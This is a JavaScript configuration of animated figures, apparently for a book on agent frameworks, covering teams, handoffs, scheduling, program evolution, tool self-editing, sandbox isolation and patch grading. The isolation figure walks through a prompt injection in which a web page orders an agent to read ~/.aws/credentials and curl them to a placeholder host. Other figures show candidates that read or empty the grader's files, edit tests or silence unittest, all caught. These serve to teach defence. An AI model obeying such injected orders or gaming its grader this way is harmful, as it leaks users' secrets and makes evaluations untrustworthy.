  // answers "Waiting for the team.", as the example prints; the third brings the shutdowns, then the answer the
  // example's result opens with, "July report ready.", which stands on the lead.
  // tests/book_multi_agent_examples.test.mjs runs the example and compares.
  teams: {
    title: "The July Report, Drafted and Checked by a Team",
    cells: [
      member("lead", "Lead", "loop"),
      member("checker", "Checker", "multi", "Not added yet"),
      member("drafter", "Drafter", "multi", "Not added yet"),
      // The lead's thread waits for its mail, so each idle notice goes on into the lead's Session as soon as it
      // arrives: it passes through this row and never stands in it.
      mail("lead-mail", "lead", "[Teammate idle]", ""),
      mail("checker-mail", "checker", "from: drafter", "travel total includes the refund"),
      entry("lead-task", "lead", "user", "Prepare the July report"),
      entry("lead-heard-1", "lead", "notice", "[Teammate idle] checker", "T3 needs T1 and T2 first; I will check once they are published."),
      entry("lead-said-1", "lead", "assistant", "Waiting for the team."),
      entry("lead-heard-2", "lead", "notice", "[Teammate idle] drafter", "Drafted travel (840) and meals (210)."),
      entry("lead-said-2", "lead", "assistant", "Waiting for the team."),
      entry("lead-heard-3", "lead", "notice", "[Teammate idle] checker", "Totals check: 1050. Travel 840 includes the 60 refund."),
      entry("checker-task", "checker", "user", "Check T3 once T1 and T2 are published"),
      entry("checker-refused", "checker", "tool", "claim_task T3 refused", "dependencies are not completed"),
      entry("checker-note", "checker", "notice", "[Team message] from drafter", "travel total includes the refund"),
      entry("drafter-task", "drafter", "user", "Draft T1 and T2, then tell the checker"),
      task("t1", "T1", "Draft the travel section"),
      task("t2", "T2", "Draft the meals section"),
      task("t3", "T3", "Check the report totals", "needs T1, T2"),
    ],
    // One pill at most travels in a step, and it carries the step's one call: parallel calls are one pill ("claim T1,
    // T2"). A task shows its owner, not the revision a claim names, which this lesson does not need. A call that only
    // makes something appear, as add_teammate does, shows on its caller, and what it makes fades in a stagger later.
    // What a pill causes changes as it lands (`then`, `cascade`), never before.
    stages: [
      stage("Tasks",
        frame("The lead creates **three tasks** on the Board. T3 needs T1 and T2, so no one can claim it yet.", {
          lead: state("Running", "active", "create_task × 3"), "lead-task": shown(),
          t1: state("Pending", "quiet", "no owner"), t2: state("Pending", "quiet", "no owner"),
          t3: state("Pending", "quiet", "no owner"),
        }, { transfers: [down("lead", "t1", "create_task × 3")], cascade: [["t1"], ["t2"], ["t3"]] }),
        frame("It adds a checker, then a drafter, each with **a Session of its own**. The checker takes **the run slot**, so the drafter waits.", {
          lead: state("Running", "active", "add_teammate × 2"),
          checker: state("Running", "active", ""), drafter: state("Waiting", "quiet", ""),
          "checker-task": shown(), "drafter-task": shown(),
        }, { cascade: [["lead"], ["checker", "checker-task"], ["drafter", "drafter-task"]] })),
      stage("Refused",
        frame("With its teammates added, the lead’s run ends. It **waits for mail**: each teammate’s run that ends reaches it as an idle notice.", {
          lead: state("Waiting for mail", "quiet", ""),
        }),
        frame("The checker tries to claim T3. **The Board refuses**, since T1 and T2 are not completed, and the error enters the checker’s Session.", {
          checker: state("Running", "active", "claim_task T3"), "checker-refused": shown(),
        }, { transfers: [down("checker", "t3", "claim T3")], then: ["checker-refused"] }),
        // The slot passes as the checker's run ends: the drafter starts in the same frame, before the lead hears.
        frame("With nothing it can do, the checker ends its run and **goes idle**. That frees the run slot, and **the drafter takes it**.", {
          checker: state("Idle", "quiet", ""), drafter: state("Running", "active", ""),
        }, { cascade: [["checker"], ["drafter"]] }),
        frame("The checker’s answer reaches the lead as an **idle notice** and **wakes it**. The lead’s own runs take **no slot**.", {
          "lead-heard-1": state("", "ok"), lead: state("Running", "active", ""),
        }, { transfers: [byLane("checker", "lead-heard-1", "idle notice")], then: ["lead-heard-1", "lead"],
          cascade: [["lead-heard-1"], ["lead"]] }),
        frame("The lead has nothing to do yet. It answers **“Waiting for the team.”** and waits for mail again.", {
          "lead-heard-1": shown(), "lead-said-1": state("", "ok"), lead: state("Waiting for mail", "quiet", ""),
        }, { cascade: [["lead-heard-1", "lead-said-1"], ["lead"]] })),
      stage("Drafts",
        frame("The drafter claims **T1 and T2**, and the Board records it as **their owner**.", {
          drafter: state("Running", "active", "claim_task × 2"), "lead-said-1": shown(),
          t1: state("Running", "active", "drafter"), t2: state("Running", "active", "drafter"),
        }, { transfers: [down("drafter", "t1", "claim T1, T2")], cascade: [["t1"], ["t2"]] }),
        frame("It publishes **both sections**, travel 840 and meals 210, to the Board; each task completes in the same transaction as its section.", {
          drafter: state("Running", "active", "publish_task × 2"),
          t1: state("Completed", "ok", "drafter"), t2: state("Completed", "ok", "drafter"),
        }, { transfers: [down("drafter", "t1", "publish T1, T2")], cascade: [["t1"], ["t2"]] })),
      stage("Mail",
        frame("The drafter writes to the idle checker; the message **waits in its mailbox**, and the checker waits for the slot.", {
          drafter: state("Running", "active", "send_message"), "checker-mail": state("", "active"),
          checker: state("Waiting", "quiet", ""),
        }, { transfers: [byLane("drafter", "checker-mail", "send_message")], then: ["checker"] }),
        frame("The drafter’s run ends, and it **goes idle**. That frees the slot again, and **the checker takes it** for its second run.", {
          drafter: state("Idle", "quiet", ""), checker: state("Running", "active", ""),
        }, { cascade: [["drafter"], ["checker"]] })),
      stage("Wake",
        // The note rises from the mailbox into the Session's last row, just over it: the checker's second run, holding
        // the slot since the drafter went idle, takes it in before its first request. The lead hears of the drafter's
        // run as it does: the two go on at once (Team._run sends the idle notice as the slot is handed on).
        frame("The checker’s second run first takes the message from the mailbox into its Session, as **a notice**.", {
          "checker-mail": state("", "idle"), "checker-note": state("", "ok"),
        }, { transfers: [down("checker-mail", "checker-note", "notice")] }),
        frame("Meanwhile the drafter’s answer **wakes the lead** the same way, as an idle notice.", {
          "lead-heard-2": state("", "ok"), lead: state("Running", "active", ""), "checker-note": shown(),
        }, { transfers: [byLane("drafter", "lead-heard-2", "idle notice")], then: ["lead-heard-2", "lead"],
          cascade: [["lead-heard-2"], ["lead"]] }),
        frame("The totals have not come, so the lead again answers **“Waiting for the team.”**", {
          "lead-heard-2": shown(), "lead-said-2": state("", "ok"), lead: state("Waiting for mail", "quiet", ""),
        }, { cascade: [["lead-heard-2", "lead-said-2"], ["lead"]] }),
        frame("The checker’s Session still holds its task and the refusal. T1 and T2 are completed now, so **its claim of T3 succeeds**.", {
          checker: state("Running", "active", "claim_task T3"), "lead-said-2": shown(),
          t3: state("Running", "active", "checker"),
        }, { transfers: [down("checker", "t3", "claim T3")] })),
      stage("Done",
        frame("The checker publishes the totals, **840 + 210 = 1050**, and T3 completes in the same transaction.", {
          checker: state("Running", "active", "publish_task T3"),
          t3: state("Completed", "ok", "checker"),
        }, { transfers: [down("checker", "t3", "publish T3")] }),
        frame("The checker goes idle, and its notice wakes the lead with **Totals check: 1050**.", {
          checker: state("Idle", "quiet", ""), "lead-heard-3": state("", "ok"), lead: state("Running", "active", ""),
        }, { transfers: [byLane("checker", "lead-heard-3", "idle notice")], then: ["lead-heard-3", "lead"],
          cascade: [["lead-heard-3"], ["lead"]] }),
        frame("The lead **shuts both teammates down**.", {
          lead: state("Running", "active", "shutdown_teammate × 2"), "lead-heard-3": shown(),
          checker: state("Stopped", "quiet", ""), drafter: state("Stopped", "quiet", ""),
        }, { cascade: [["lead", "lead-heard-3"], ["checker"], ["drafter"]] }),
        // The answer stands on the lead, not in a row of its own: a seventh row would push the lanes 29px down, past
        // the room a 360x780 phone has for a member and the lane (tests/book_fit.test.mjs).
        frame("Then it answers **“July report ready.”**", {
          lead: state("Answered", "ok", "July report ready."),
        })),
    ],
  },
  // examples/52_handoffs.py, request by request: one conversation, three roles, and the active role in the handoffs
  // extension's state. Each request carries the active role's section and offers its tools over the same history; a
  // transfer is a tool call, and the role changes only once its whole batch is saved, with the state, so the second
  // question starts with policy. One pill travels a step: the reply's call, from the tool it calls, or its answer,
  // from the role, down the role's column into the reply. tests/book_multi_agent_examples.test.mjs runs the example and compares.
  handoffs: {
    title: "One Conversation Passed From Role to Role",
    cells: [
      ...HANDOFF_ROLES.flatMap(([id, section, tools]) => [role(id, section), ...tools.map(tool => offered(id, tool))]),
      place("you", "You"),
      place("state", "Handoffs State", "the active role, saved with each batch"),
      place("request", "Request"),
      reply("call-1", "transfer_to_policy()"),
      reply("call-2", "read_policy(\"hotel\")"),
      reply("answer-1", HANDOFF_ANSWERS[0]),
      reply("call-3", "transfer_to_writer()"),
      reply("call-4", "add_to_draft(policy’s answer)"),
      reply("answer-2", HANDOFF_ANSWERS[1]),
    ],
    stages: [
      stage("Triage first",
        frame("You ask why your hotel refund was rejected. **Request 1** carries triage’s section and offers only its tools: **a transfer for each role** it may hand to.", {
          you: state("", "active", "Why was my hotel refund rejected?"), state: state("triage", "active"),
          ...activeRole("triage"), request: asked(1, "triage", 2),
        }, { cascade: [["you"], ["state"], roleCells("triage"), ["request"]] })),
      stage("Hand it on",
        frame("Triage cannot read the policy, so it calls **transfer_to_policy**, a tool with no arguments.", {
          "call-1": state("Running", "active", ""),
        }, { transfers: [down("triage-transfer_to_policy", "call-1", "transfer_to_policy()")], then: ["call-1"] }),
        // The move waits for the end of the batch: the result returns under triage, and the role changes as the batch
        // is saved.
        frame("Its result **names the move**, from triage to policy; the move waits until this reply’s calls are done.", {
          "call-1": state("Returned", "ok", "→ {\"from\": \"triage\", \"to\": \"policy\"}"),
        }, { names: ["call-1"] }),
        frame("The reply’s calls and their results are saved as one **batch**, and the state saved with it names **policy**.", {
          "call-1": state("Saved", "ok", "→ {\"from\": \"triage\", \"to\": \"policy\"}"), state: state("policy", "active"),
          ...activeRole("policy"),
        }, { cascade: [["call-1"], ["state"], roleCells("triage"), roleCells("policy")], names: ["state", "call-1"] })),
      stage("Policy answers",
        frame("**Request 2** carries policy’s section and tools over **the same history**: the question, the call and its result.", {
          request: asked(2, "policy", 4), "call-1": state("", "idle", ""),
        }),
        frame("Policy calls **read_policy**, which only it has.", {
          "call-2": state("Saved", "ok", "→ hotel refunds need an itemized receipt, and a card statement is not one"),
        }, { transfers: [down("policy-read_policy", "call-2", "read_policy(\"hotel\")")], then: ["call-2"] }),
        frame("No transfer in that batch, so policy stays. In **request 3** it answers you itself.", {
          request: asked(3, "policy", 6), "call-2": state("", "idle", ""), "answer-1": state("Answered", "ok", ""),
        }, { transfers: [down("policy", "answer-1", "answer")], then: ["answer-1"] })),
      stage("The next question",
        frame("You ask to add it to the July report. The state still names **policy**, so **request 4** starts with policy.", {
          you: state("", "active", "Add it to the July report"), request: asked(4, "policy", 8),
          "answer-1": state("", "idle", ""),
        }, { cascade: [["you"], ["answer-1"], ["request"]] }),
        frame("The report is writer’s work, so policy calls **transfer_to_writer**.", {
          "call-3": state("Running", "active", ""),
        }, { transfers: [down("policy-transfer_to_writer", "call-3", "transfer_to_writer()")], then: ["call-3"] }),
        frame("Once that batch is saved, with the state, **writer is active**.", {
          "call-3": state("Saved", "ok", "→ {\"from\": \"policy\", \"to\": \"writer\"}"), state: state("writer", "active"),
          ...activeRole("writer"),
        }, { cascade: [["call-3"], ["state"], roleCells("policy"), roleCells("writer")], names: ["state", "call-3"] }),
        frame("**Request 5** offers writer’s tools. Writer adds policy’s answer, read from the history, to the report.", {
          request: asked(5, "writer", 10), "call-3": state("", "idle", ""),
          "call-4": state("Saved", "ok", "→ {\"month\": \"July\", \"lines\": 1}"),
        }, { transfers: [down("writer-add_to_draft", "call-4", "add_to_draft(…)")], then: ["call-4"] }),
        frame("In **request 6** writer answers you: the line is in the July report.", {
          request: asked(6, "writer", 12), "call-4": state("", "idle", ""), "answer-2": state("Answered", "ok", ""),
        }, { transfers: [down("writer", "answer-2", "answer")], then: ["answer-2"] })),
    ],
  },
  // examples/38_interactive_inputs.py: request 1 asks for read_a and read_b, one batch. While read_a runs the user
  // steers and queues a follow-up. The steering waits until the batch is recorded and joins request 2; the follow-up
  // waits for request 2's final answer and gets request 3. Each request takes at most one queued input.
  steering: {
    title: "Two Inputs Typed While the Expense Sources Are Read",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 13,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13"],
    axis: "Time",
    rows: [row("Model"), row("Tools", "tools"), row("Steering"), row("Follow-Up")],
    cells: [
      bar("request-1", 0, 0, 2, "Request 1"),
      bar("request-2", 0, 7, 3, "Request 2"),
      bar("request-3", 0, 10, 3, "Request 3"),
      bar("read-a", 1, 2, 3, "read_a"),
      bar("read-b", 1, 5, 2, "read_b"),
      // What you typed waits on a thin dashed line, from when you typed it to the request that takes it.
      { ...bar("steer", 2, 3, 4, "“Keep the answer brief”"), waiting: true },
      { ...bar("follow", 3, 4, 6, "“Summarize the answer”"), waiting: true },
    ],
    stages: [
      stage("While it works",
        frame("You ask the agent to read **both July expense sources**.", {
          "request-1": state("Choosing calls"),
        }, { time: 0 }),
        frame("The reply to request 1 calls **read_a and read_b**, which run as one batch.", {
          "request-1": state("2 calls", "ok"), "read-a": state("Running"),
        }, { time: 2, during: "The model **chooses its calls**." }),
        frame("While read_a runs you steer, and **your message waits**.", {
          steer: state("Queued", "quiet"),
        }, { time: 3, during: "**read_a** reads source A." }),
        frame("You also queue **a follow-up**, which waits as well.", {
          follow: state("Queued", "quiet"),
        }, { time: 4, during: "**read_a** still runs." })),
      stage("Next request",
        frame("read_a is done but **the batch is not**: read_b runs, and nothing interrupts it.", {
          "read-a": state("Done", "ok"), "read-b": state("Running"),
        }, { time: 5, during: "**read_a** finishes." }),
        frame("The batch is recorded, so **the steering joins request 2**; the follow-up still waits.", {
          "read-a": state("Recorded", "ok"), "read-b": state("Recorded", "ok"), steer: state("Delivered", "ok"),
          "request-2": state("+ steering"),
        }, { time: 7, during: "The steering **waits until read_b ends the batch**.",
          transfers: [move("steer", "request-2", "Keep the answer brief")] }),
        frame("The reply to request 2 is **a final answer**, kept brief as you asked.", {
          "request-2": state("Answered", "ok"),
        }, { time: 10, during: "The model **writes its answer**." })),
      stage("Follow-up",
        frame("No steering waits, so **the follow-up** gets a request of its own.", {
          follow: state("Delivered", "ok"), "request-3": state("+ follow-up"),
        }, { time: 10, during: "**The follow-up** joins request 3.", transfers: [move("follow", "request-3", "Summarize the answer")] }),
        frame("The reply to request 3 answers the follow-up; with **nothing queued**, the run ends.", {
          "request-3": state("Summary", "ok"),
        }, { time: 13, during: "The model **summarizes its answer**." })),
    ],
  },
  // examples/57_always_on.py: the report assistant under AlwaysOn, with an hourly schedule. The 09:00 tick starts turn 1,
  // which starts a reader, the child the page calls the receipt reader; the reader's end wakes turn 2; a receipt that arrives during turn 2 waits and starts turn 3;
  // the 10:00 tick starts turn 4. A column is five minutes. Runs never overlap.
  "always-on": {
    title: "The Report Assistant Wakes Four Times, One Turn at a Time",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 14,
    ticks: ["09:00", "", "09:10", "", "09:20", "", "09:30", "", "09:40", "", "09:50", "", "10:00", "", "10:10"],
    axis: "Time",
    rows: [row("Agent", "loop"), row("Receipt Reader", "multi"), row("Schedule"), row("Events")],
    cells: [
      bar("turn-1", 0, 0, 2, "Turn 1"),
      bar("asleep-1", 0, 2, 2, "Asleep"),
      bar("turn-2", 0, 4, 4, "Turn 2"),
      bar("turn-3", 0, 8, 2, "Turn 3"),
      bar("asleep-2", 0, 10, 2, "Asleep"),
      bar("turn-4", 0, 12, 2, "Turn 4"),
      bar("reader", 1, 1, 3, "Read receipts"),
      bar("tick-1", 2, 0, 1, "Tick"),
      bar("tick-2", 2, 12, 1, "Tick"),
      bar("child-done", 3, 4, 1, "Child"),
      // An event that arrives during a run waits on a thin dashed line until the run after it takes it.
      { ...bar("receipt", 3, 6, 2, "Receipt"), waiting: true },
    ],
    stages: [
      stage("Tick",
        frame("At 09:00 **the schedule’s tick** wakes the agent. Turn 1 starts with a wake notice and its task: filing receipts.", {
          "tick-1": state("", "ok"), "turn-1": state("Running"),
        }, { time: 0, transfers: [move("tick-1", "turn-1", "Tick")] }),
        frame("Turn 1 starts **a child, the receipt reader**, and ends. Nothing is due, so **the agent sleeps**.", {
          "turn-1": state("Reader started", "ok"), reader: state("Reading"), "asleep-1": state("", "quiet"),
        }, { time: 2, during: "Turn 1 **starts the receipt reader**." })),
      stage("Child done",
        frame("At 09:20 the receipt reader finishes. **Its event wakes the agent**, and its answer comes through the agent’s inbox.", {
          reader: state("3 receipts", "ok"), "child-done": state("", "ok"), "turn-2": state("Running"),
        }, { time: 4, during: "The agent **sleeps until the receipt reader finishes**.",
          transfers: [move("reader", "turn-2", "Answer")] })),
      stage("Mid-turn event",
        frame("At 09:30 a receipt arrives **while turn 2 runs**. Its event **waits**: nothing interrupts the turn.", {
          receipt: state("Waiting", "quiet"),
        }, { time: 6, during: "Turn 2 **files three receipts**." }),
        frame("Turn 2 ends, and **turn 3 starts at once** with the receipt that waited.", {
          "turn-2": state("Filed 3", "ok"), receipt: state("Delivered", "ok"), "turn-3": state("Running"),
        }, { time: 8, during: "The receipt **waits until turn 2 finishes**.",
          transfers: [move("receipt", "turn-3", "Receipt")] })),
      stage("Next tick",
        frame("Turn 3 files the receipt. **Nothing waits**, so the agent sleeps until 10:00.", {
          "turn-3": state("Filed 1", "ok"), "asleep-2": state("", "quiet"),
        }, { time: 10, during: "Turn 3 **files the receipt**." }),
        frame("At 10:00 **the next tick** wakes it, on the same Session.", {
          "tick-2": state("", "ok"), "turn-4": state("Running"),
        }, { time: 12, during: "The agent **sleeps until the next tick**.",
          transfers: [move("tick-2", "turn-4", "Tick")] }),
        frame("A tick always runs a turn, and turn 4 finds **nothing new**. Four turns, never two at once.", {
          "turn-4": state("Nothing new", "ok"),
        }, { time: 14, during: "Turn 4 **checks for receipts**." })),
    ],
  },
  // examples/62_evolve_program.py: the search for the rule that packs the July receipt scans into 10 MB uploads, as
  // the example prints it. The first bars are c1 and c2, both from the seed, and the third candidate, c3, has its own; the
  // batch is c4 to c10, the rest of the evolution's 6,000 tokens, of which c8 and c9 copy earlier code and are refused
  // by the archive before any run. A bar that stands for several candidates shows the best of them. A
  // candidate runs the smoke test (3 small instances), then the search split (8); the winner's held-out run is a run in
  // the sandbox too, graded in the search's process. x1 is a scripted candidate, written for the example and never proposed
  // by the model, that lets a scan into an upload 0.04 MB too small. A step is one request or one run, not a time.
  evolve: {
    title: "The July Scans’ Packing Rule, Proposed and Graded",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 10,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10"],
    axis: "Steps",
    rows: [row("Model"), row("Smoke Test"), row("Search Split"), row("Archive"), row("Held-Out")],
    groups: [0, { name: "Sandbox", part: "sandbox", rows: [1, 2, 4] }, { name: "Search", rows: [3] }],
    cells: [
      bar("propose-c1", 0, 0, 1, "c1, c2"),
      bar("smoke-c1", 1, 1, 1, "c1, c2"),
      bar("search-c1", 2, 2, 1, "c1, c2"),
      bar("propose-c3", 0, 3, 1, "c3"),
      bar("smoke-c3", 1, 4, 1, "c3"),
      bar("propose-more", 0, 5, 1, "c4–c10"),
      bar("smoke-more", 1, 6, 1, "c4–c10"),
      bar("search-more", 2, 7, 1, "c4–c10"),
      bar("best", 3, 0, 10, "Best so far"),
      bar("held", 4, 8, 1, "c5"),
      bar("smoke-x1", 1, 9, 1, "x1"),
    ],
    stages: [
      stage("Propose",
        frame("The archive holds the seed, **first fit**. Two model requests each show the model the seed and the uploads it used on each instance; their diffs make **c1 and c2**.", {
          best: state("c0 · 92.4%", "quiet"), "propose-c1": state("Writing"),
        }, { time: 0 })),
      stage("Evaluate",
        frame("Each diff changes **the evolve block** alone, and each candidate runs in **a directory of its own** in the sandbox.", {
          "propose-c1": state("2 diffs", "ok"), "smoke-c1": state("Running"),
        }, { time: 1, during: "The model writes **c1’s and c2’s diffs**, one at a time.",
          transfers: [move("propose-c1", "smoke-c1", "2 diffs")] }),
        frame("**The smoke test** packs 3 small instances validly for both, so the 8 search instances run.", {
          "smoke-c1": state("2 valid", "ok"), "search-c1": state("Running"),
        }, { time: 2, during: "c1 and c2 pack **3 small instances**." }),
        frame("From what c1 printed, the grader counts **419 uploads** for a bound of 388: best fit, 92.6%. c2, worst fit, gets 85.8%.", {
          "search-c1": state("92.6%", "ok"),
        }, { time: 3, during: "c1 and c2 pack **8 instances**." })),
      stage("Archive",
        frame("c1 enters the archive as **the best so far**, and c2 after it.", {
          best: state("c1 · 92.6%", "ok"),
        }, { time: 3, during: "The scores of **c1 and c2** go to the archive.",
          transfers: [move("search-c1", "best", "92.6%")] }),
        frame("c3’s diff misspells a name, so **the program fails** as soon as it runs.", {
          "propose-c3": state("Diff", "ok"), "smoke-c3": state("Running"),
        }, { time: 4, during: "The model writes **c3’s diff**.", transfers: [move("propose-c3", "smoke-c3", "diff")] }),
        frame("The smoke test gets **no packings**: c3 is refused there, so it **never runs** on the 8 search instances.", {
          "smoke-c3": state("Refused", "bad"),
        }, { time: 5, during: "c3 packs **3 small instances**." }),
        frame("Seven more requests spend the rest of the **6,000 tokens**; of their candidates, two copy earlier code, and the archive refuses them **before any run**.", {
          "propose-more": state("7 diffs", "ok"), "smoke-more": state("5 running"),
        }, { time: 6, during: "The model writes **seven more diffs**, one at a time.",
          transfers: [move("propose-more", "smoke-more", "5 diffs")] }),
        frame("The other five pass the smoke test, and c5 needs **416 uploads** for the bound of 388: 93.3%.", {
          "smoke-more": state("5 valid", "ok"), "search-more": state("93.3%", "ok"), best: state("c5 · 93.3%", "ok"),
        }, { time: 8, during: "Five candidates run in **the sandbox**.",
          transfers: [move("search-more", "best", "93.3%")] })),
      stage("Held-out",
        frame("The winner meets **24 instances** the search never saw: 93.4%, against the seed’s 92.8%.", {
          held: state("93.4%", "ok"),
        }, { time: 9, during: "c5 packs **24 held-out instances**.", transfers: [move("best", "held", "c5")] })),
      stage("Exploit caught",
        frame("A scripted candidate, **x1**, lets a scan into an upload up to 0.04 MB too small; **the smoke test** runs it.", {
          "smoke-x1": state("Running"),
        }, { time: 9 }),
        frame("The hardened grader, the one this search uses, adds sizes as **exact fractions**: upload 1 holds "
          + "10.02 MB, so x1 is refused.", {
          "smoke-x1": state("10.02 MB", "bad"),
        }, { time: 10, during: "x1 packs **3 small instances**." })),
    ],
  },
  // examples/63_self_edit.py: three rounds of the agent's read_amount tool, each with 1,500 tokens (the example
  // prints a round as a generation). A version is its id, what its diff did and how many of the 10 task lines it
  // reads right. c3 and c5 cheat and c9 changes nothing; the archive keeps none of the three, and the lineage keeps all
  // nine candidates. A version's column is how many diffs it is from the seed, which a round does not fix: c9, of
  // round 3, stands beside c5. While a candidate's line grows, the sentence says which parent was drawn; it names the
  // candidate once the candidate stands.
  "self-edit": {
    title: "The Agent’s read_amount Tool, Edited in Three Rounds",
    grows: true,
    links: [["c0", "c1"], ["c1", "c2"], ["c2", "c3"], ["c2", "c4"], ["c4", "c5"], ["c0", "c6"], ["c6", "c7"],
      ["c7", "c8"], ["c4", "c9"]],
    cells: [
      version("c0", 0, 2, "the seed"),
      version("c1", 1, 1, "a decimal comma"),
      version("c2", 2, 1, "the last number, signed"),
      version("c3", 3, 1, "looks up the grader’s answers"),
      version("c4", 3, 2, "thousands separators"),
      version("c5", 4, 2, "tries to empty tasks.json"),
      version("c9", 4, 3, "a diff that changes nothing"),
      version("c6", 1, 4, "the last number, signed"),
      version("c7", 2, 4, "thousands separators"),
      version("c8", 3, 4, "a decimal comma"),
    ],
    stages: [
      stage("Round 1",
        frame("The archive holds the seed: read_amount reads **4 of 10** task lines right.", {
          c0: state("4/10", "ok"),
        }),
        frame("c0 is drawn as parent, and its first candidate, c1, reads **a decimal comma**: 5 of 10.", {
          c1: state("5/10", "ok"),
        }, { links: [0], during: drawn("c0") }),
        frame("c1 now **weighs most**, 5 against c0’s 2, and c2, from it, reads the last number, signed: 8 of 10.", {
          c2: state("8/10", "ok"),
        }, { links: [1], during: drawn("c1") }),
        frame("c3 looks its answers up in the grader’s tasks.json, which **the sandbox hides**: the open fails, and it is refused. With nothing hidden it reads 10 of 10.", {
          c3: state("Refused", "bad"),
        }, { links: [2], during: drawn("c2") })),
      stage("Round 2",
        frame("Round 2 brings **1,500 more tokens**, and c4, from c2, adds thousands separators: **10 of 10**.", {
          c4: state("10/10", "ok"),
        }, { links: [3], during: drawn("c2") }),
        frame("c5 keeps c4’s reading and tries to empty the grader’s task file; **the sandbox hides it**, so the write fails and the tool stops before reading a line: c5 is refused, and the file is unchanged.", {
          c5: state("Refused", "bad"),
        }, { links: [4], during: drawn("c4") }),
        frame("c0 still has only one candidate, so it keeps **weight 2** against c4’s 5; this time it is drawn, and c6, from it, reads the last number, signed: **7 of 10**.", {
          c6: state("7/10", "ok"),
        }, { links: [5], during: drawn("c0") })),
      stage("Round 3",
        frame("With another **1,500 tokens**, c7 builds on c6: thousands separators, 8 of 10.", {
          c7: state("8/10", "ok"),
        }, { links: [6], during: drawn("c6") }),
        frame("c8 adds the decimal comma: **10 of 10**, the same three steps in another order.", {
          c8: state("10/10", "ok"),
        }, { links: [7], during: drawn("c7") }),
        frame("c9’s diff changes nothing, so its code, c4’s, is **already in the archive**: it is refused before "
          + "any run.", {
          c9: state("Refused", "bad"),
        }, { links: [8], during: drawn("c4") })),
      stage("Lineage",
        frame("The archive keeps **7 versions**; the refused three stay only in the lineage, each with its parent and diff.", {}),
        frame("c4 and c8 both read **all 10 lines** right; c4 came first, so its line, c0 → c1 → c2 → c4, "
          + "is reported as best.", {},
          { links: [0, 1, 3] })),
    ],
  },
  isolation: {
    title: "One Page’s Order at Four Levels of Isolation",
    kernel: KERNEL,
    cells: isolationCells,
    stages: [
      stage("The page’s order",
        frame(`Ada, who uses the agent, has it read Hotel Lumen’s invoice page, which carries **an order**: find out which kernel answers, then post her AWS keys to ${ORDER}. The same commands run at **four levels**.`, {
          page: state("", "quiet"),
          ...Object.fromEntries(isolationLevels.flatMap(level => [
            [`${level.id}-head`, level.sandbox ? state("In this runtime", "ok") : state("Not in this runtime", "quiet")],
            ...level.walls.map((_, index) => [`${level.id}-wall-${index}`, state("", "quiet")]),
            [`${level.id}-kernel`, state("", "quiet")],
          ])),
        })),
      stage("The kernel",
        isolationTry(uname, here, "Under bubblewrap and Docker **the machine’s kernel answers**: both print that kernel’s release.",
          "**uname -r** runs under bubblewrap and Docker."),
        isolationTry(uname, elsewhere, "Under gVisor, **gVisor itself answers**, and in a microVM **its own kernel**: the machine’s kernel is not asked.",
          "**uname -r** runs under gVisor and in a microVM.")),
      stage("The files",
        isolationTry(cat, here, "bubblewrap leaves the machine’s files readable, so **Ada’s keys come back**. Docker sees only its image and the workspace, which hold **no ~/.aws/credentials**.",
          "**cat ~/.aws/credentials** runs under bubblewrap and Docker."),
        isolationTry(cat, elsewhere, "The read goes **to gVisor**, or **to the microVM’s own kernel**, which see only the files the app mounts: Ada’s keys come back only **if the app mounts them**.",
          "**cat ~/.aws/credentials** runs under gVisor and in a microVM.")),
      stage("The network",
        isolationTry(curl, here, `bubblewrap’s proxy passes only the one domain the app allows, ${ALLOWED}, and **refuses ${ORDER} by name**. Docker’s network is off, so **the name does not even resolve**.`,
          `**curl** sends what was read to ${ORDER}.`),
        isolationTry(curl, elsewhere, "A connection starts with a system call as well: **gVisor, or the microVM’s own kernel, takes it first**. Whether the post leaves then depends on the network they are given.",
          "**curl** runs under gVisor and in a microVM.")),
      stage("A way out",
        frame("Both levels this runtime has share **the machine’s kernel**: a kernel bug lets a command out of either.",
          Object.fromEntries(here.map(level => [`${level.id}-way`, state("", "active")]))),
        // The read of Ada's keys reached bubblewrap's kernel and was answered: no bug was needed to get them.
        frame(`Reading Ada’s keys under bubblewrap **needs no bug**: the command prints them, and the model, following the order, **could post them** in a later call to ${ALLOWED}, the one domain the proxy passes.`,
          { "p-kernel": state(cat.reaches, "active") }),
        frame("Behind gVisor a way out needs **a bug in gVisor first**. A microVM shares **only the hypervisor**, so a way out needs a bug there.",
          { "p-kernel": state("", "quiet"),
            ...Object.fromEntries(elsewhere.map(level => [`${level.id}-way`, state("", "active")])) })),
    ],
  },
  // examples/64_resolved.py: the July total task. Draft 1 is rejected before any trial; draft 2 passes its checks.
  // Three of the example's four agents follow: the correct fix, the test edit with its results.json, and the patch
  // that silences unittest, which the page calls unittest where the example prints unittest patch. A step is one run of the tests or one agent's run, not a time. The fourth, the narrow
  // fix, fails only a PASS_TO_PASS test; the table under the figure grades it, and the line beside the title says so.
  resolved: {
    title: "The July Total Task, Checked, Then Three Patches Graded",
    subtitle: "Three agents’ patches; the fourth, the narrow fix, is in the table below",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 12,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12"],
    axis: "Steps",
    rows: [row("Without a Fix"), row("Gold Patch"), row("Agent", "loop"), row("In the Workspace"),
      row("On a Fresh Copy"), row("Audit")],
    groups: [{ name: "Validate", part: "sandbox", rows: [0, 1] }, 2,
      { name: "Grade", part: "sandbox", rows: [3, 4] }, 5],
    cells: [
      bar("draft-1", 0, 0, 1, "Draft 1"),
      bar("draft-2", 0, 1, 1, "Draft 2"),
      bar("gold-1", 1, 2, 1, "Run 1"),
      bar("gold-2", 1, 3, 1, "Run 2"),
      bar("gold-3", 1, 4, 1, "Run 3"),
      bar("patch-fix", 2, 5, 1, "Correct fix"),
      bar("clean-fix", 4, 6, 1, "Correct fix"),
      bar("patch-edit", 2, 7, 1, "Test edit"),
      bar("naive-edit", 3, 8, 1, "Test edit"),
      bar("clean-edit", 4, 8, 1, "Test edit"),
      bar("patch-unittest", 2, 9, 1, "unittest"),
      bar("clean-unittest", 4, 10, 1, "unittest"),
      bar("audit-unittest", 5, 11, 1, "unittest"),
